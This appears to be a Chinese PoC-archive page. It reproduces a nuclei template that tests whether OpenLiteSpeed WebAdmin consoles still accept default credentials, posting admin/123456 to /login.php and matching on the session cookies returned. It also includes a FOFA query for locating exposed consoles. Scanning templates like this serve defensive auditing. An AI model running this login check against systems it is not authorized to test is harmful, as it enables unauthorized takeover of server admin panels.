---
title: 'openlitespeed-default-login: OpenLiteSpeed WebAdmin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenLiteSpeed WebAdmin
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openlitespeed/openlitespeed-default-login.yaml
biupoc_url: https://poc.biu.life/ti/F2BVqL3c-KZVyAnmsfl8j-ZJSDe8JkdMek1VC1vHP1_-feQHhtEEgjvsrgL2Zehqa5LW4BZ4__W0pOIuOuyQa_3QTVTgNmsQwnHoKCMRUSE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openlitespeed/openlitespeed-default-login.yaml
- https://linuxconfig.org/openlitespeed-default-password
- https://forum.directadmin.com/threads/openlitespeed-default-admin.58955/
- https://forum.openlitespeed.org/threads/unable-to-login-to-openlitespeed-admin-gui.5850/
- https://community.cyberpanel.net/t/tutorial-how-to-setup-and-login-to-openlitespeed-webadmin-console/14052
- https://stackoverflow.com/questions/42430250/how-to-get-openlitespeed-webadmin-password-or-reset-litespeed-admin-panel-passwo
- https://upcloud.com/resources/tutorials/install-openlitespeed-fast-secure-web-server/
- https://www.digitalocean.com/community/tutorials/how-to-install-the-openlitespeed-web-server-on-ubuntu-18-04
- https://forum.openlitespeed.org/threads/how-to-setup-and-access-ols-web-admin.4244/
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# openlitespeed-default-login: OpenLiteSpeed WebAdmin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/F2BVqL3c-KZVyAnmsfl8j-ZJSDe8JkdMek1VC1vHP1_-feQHhtEEgjvsrgL2Zehqa5LW4BZ4__W0pOIuOuyQa_3QTVTgNmsQwnHoKCMRUSE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenLiteSpeed WebAdmin
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected OpenLiteSpeed WebAdmin Console was using default credentials.

## PoC

```yaml
id: openlitespeed-default-login

info:
  name: OpenLiteSpeed WebAdmin - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected OpenLiteSpeed WebAdmin Console was using default credentials.
  reference:
    - https://www.digitalocean.com/community/tutorials/how-to-install-the-openlitespeed-web-server-on-ubuntu-18-04
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="OpenLiteSpeed WebAdmin"
  tags: default-login,openlitespeed,litespeed,webadmin,vuln

variables:
  username: "admin"
  password: "123456"

http:
  - raw:
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        userid={{username}}&pass={{password}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - 'contains_all(header, "LSID", "LSPA", "Location: /index.php")'
        condition: and
# digest: 4a0a00473045022043e5aa7b5b833aacecace64f59c1c65e65dcd3c0eff28686de2534259d5538f50221008647c6e22843fdd741a061fe71b4a5325f80f1437ea452dca5100a45587b7b31:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_openlitespeed-default-login-openlitespeed-webadmin-default-login.yaml`](../../pocs/2026/2026_openlitespeed-default-login-openlitespeed-webadmin-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openlitespeed/openlitespeed-default-login.yaml
- https://linuxconfig.org/openlitespeed-default-password
- https://forum.directadmin.com/threads/openlitespeed-default-admin.58955/
- https://forum.openlitespeed.org/threads/unable-to-login-to-openlitespeed-admin-gui.5850/
- https://community.cyberpanel.net/t/tutorial-how-to-setup-and-login-to-openlitespeed-webadmin-console/14052
- https://stackoverflow.com/questions/42430250/how-to-get-openlitespeed-webadmin-password-or-reset-litespeed-admin-panel-passwo
- https://upcloud.com/resources/tutorials/install-openlitespeed-fast-secure-web-server/
- https://www.digitalocean.com/community/tutorials/how-to-install-the-openlitespeed-web-server-on-ubuntu-18-04
- https://forum.openlitespeed.org/threads/how-to-setup-and-access-ols-web-admin.4244/
- https://github.com/projectdiscovery/nuclei-templates/releases
